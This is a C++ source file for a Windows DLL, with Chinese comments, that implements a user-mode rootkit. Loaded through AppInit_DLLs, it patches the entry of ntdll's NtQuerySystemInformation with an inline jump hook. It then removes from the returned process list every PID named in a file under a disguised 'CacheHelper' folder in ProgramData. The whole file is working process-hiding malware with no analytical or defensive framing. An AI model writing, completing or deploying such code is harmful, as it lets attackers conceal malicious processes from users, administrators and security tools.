#include "pch.h"

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

// 用户态 winternl.h 未声明 57（SystemExtendedProcessInformation），按数值比较。
static const ULONG kSystemProcessInformation = (ULONG)SystemProcessInformation;        // 5
static const ULONG kSystemExtendedProcessInformation = 57;

// AppInit.DLL：安装 inline hook，过滤 SYSTEM_PROCESS_INFORMATION 链中位于
// C:\ProgramData\CacheHelper\hide.pids 的 PID。
static const wchar_t* kPolicyPath = L"C:\\ProgramData\\CacheHelper\\hide.pids";

struct HookState {
    BYTE* target = nullptr;
    BYTE* trampoline = nullptr;
    volatile LONG initialized = 0;
};
static HookState g_state;

using NtQuerySystemInformationFn = NTSTATUS(NTAPI*)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);
static NtQuerySystemInformationFn g_real = nullptr;

static std::vector<DWORD> LoadHiddenPids() {
    std::vector<DWORD> pids;
    FILE* f = nullptr;
    if (_wfopen_s(&f, kPolicyPath, L"r") != 0 || !f) return pids;
    char line[64];
    while (fgets(line, sizeof(line), f)) {
        DWORD pid = 0;
        if (sscanf_s(line, "%lu", &pid) == 1 && pid != 0) pids.push_back(pid);
    }
    fclose(f);
    return pids;
}

static bool IsHidden(DWORD pid, const std::vector<DWORD>& pids) {
    for (DWORD p : pids) if (p == pid) return true;
    return false;
}

// 重建 SYSTEM_PROCESS_INFORMATION 链：只保留未隐藏条目，原地前移并重算 NextEntryOffset/返回长度。
static void FilterSystemProcessInfo(PVOID buf, ULONG len, SYSTEM_INFORMATION_CLASS cls, PULONG retLen) {
    if ((ULONG)cls != kSystemProcessInformation && (ULONG)cls != kSystemExtendedProcessInformation) return;
    auto pids = LoadHiddenPids();
    if (pids.empty()) return;

    BYTE* base = (BYTE*)buf;
    ULONG total = (retLen && *retLen) ? *retLen : len;
    if (total == 0 || total > len) total = len;

    BYTE* cur = base;
    BYTE* write = base;
    BYTE* prevWritten = nullptr;
    while (cur && cur >= base && cur + sizeof(SYSTEM_PROCESS_INFORMATION) <= base + total) {
        auto* e = (SYSTEM_PROCESS_INFORMATION*)cur;
        ULONG off = e->NextEntryOffset;
        BYTE* next = (off && cur + off < base + total) ? cur + off : nullptr;
        ULONG entrySize = off ? off : (ULONG)((base + total) - cur);
        DWORD pid = (DWORD)(ULONG_PTR)e->UniqueProcessId;
        bool hidden = pid != 0 && IsHidden(pid, pids);
        if (!hidden) {
            if (write != cur) memmove(write, cur, entrySize);
            auto* we = (SYSTEM_PROCESS_INFORMATION*)write;
            we->NextEntryOffset = 0;
            if (prevWritten) ((SYSTEM_PROCESS_INFORMATION*)prevWritten)->NextEntryOffset = (ULONG)(write - prevWritten);
            prevWritten = write;
            write += entrySize;
        }
        cur = next;
    }
    if (prevWritten) ((SYSTEM_PROCESS_INFORMATION*)prevWritten)->NextEntryOffset = 0;
    if (retLen) *retLen = (ULONG)(write - base);
}

static NTSTATUS NTAPI HookedNtQuerySystemInformation(
    SYSTEM_INFORMATION_CLASS cls, PVOID buf, ULONG len, PULONG retLen) {
    NTSTATUS st = g_real(cls, buf, len, retLen);
    if (NT_SUCCESS(st) && buf &&
        ((ULONG)cls == kSystemProcessInformation || (ULONG)cls == kSystemExtendedProcessInformation)) {
        FilterSystemProcessInfo(buf, len, cls, retLen);
    }
    return st;
}

static bool InstallHook() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return false;
    BYTE* target = (BYTE*)GetProcAddress(ntdll, "NtQuerySystemInformation");
    if (!target) return false;
    // 校验 x64 syscall stub：4C 8B D1 B8（mov r10,rcx; mov eax,imm32）
    if (!(target[0] == 0x4C && target[1] == 0x8B && target[2] == 0xD1 && target[3] == 0xB8)) return false;

    // 入口覆盖 16 字节（FF 25 + 绝对地址 8 字节 + NOP2）；trampoline 复制同样 16 字节的
    // 完整指令边界（mov r10,rcx + mov eax,imm32 + test byte ptr [7FFE0308h],1），再跳回 target+16。
    const SIZE_T kCopy = 16;
    BYTE* tramp = (BYTE*)VirtualAlloc(nullptr, 64, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!tramp) return false;
    memcpy(tramp, target, kCopy);
    BYTE* back = tramp + kCopy;
    back[0] = 0xFF; back[1] = 0x25; back[2] = 0x00; back[3] = 0x00;
    back[4] = 0x00; back[5] = 0x00;
    *(void**)(back + 6) = (void*)(target + kCopy);

    g_real = (NtQuerySystemInformationFn)tramp;
    g_state.target = target;
    g_state.trampoline = tramp;

    DWORD old = 0;
    if (!VirtualProtect(target, kCopy, PAGE_EXECUTE_READWRITE, &old)) return false;
    BYTE patch[16];
    patch[0] = 0xFF; patch[1] = 0x25; patch[2] = 0x00; patch[3] = 0x00;
    patch[4] = 0x00; patch[5] = 0x00;
    *(void**)(patch + 6) = (void*)&HookedNtQuerySystemInformation;
    patch[14] = 0x90; patch[15] = 0x90;
    memcpy(target, patch, kCopy);
    VirtualProtect(target, kCopy, old, &old);
    FlushInstructionCache(GetCurrentProcess(), target, kCopy);
    return true;
}

static DWORD WINAPI InstallThread(LPVOID) {
    InstallHook();
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);
        if (InterlockedCompareExchange(&g_state.initialized, 1, 0) == 0) {
            // 在加载器锁外的工作线程中安装 hook，避免在 DllMain 内做 VirtualProtect。
            HANDLE t = CreateThread(nullptr, 0, InstallThread, nullptr, 0, nullptr);
            if (t) CloseHandle(t);
            else InstallHook();
        }
    }
    return TRUE;
}
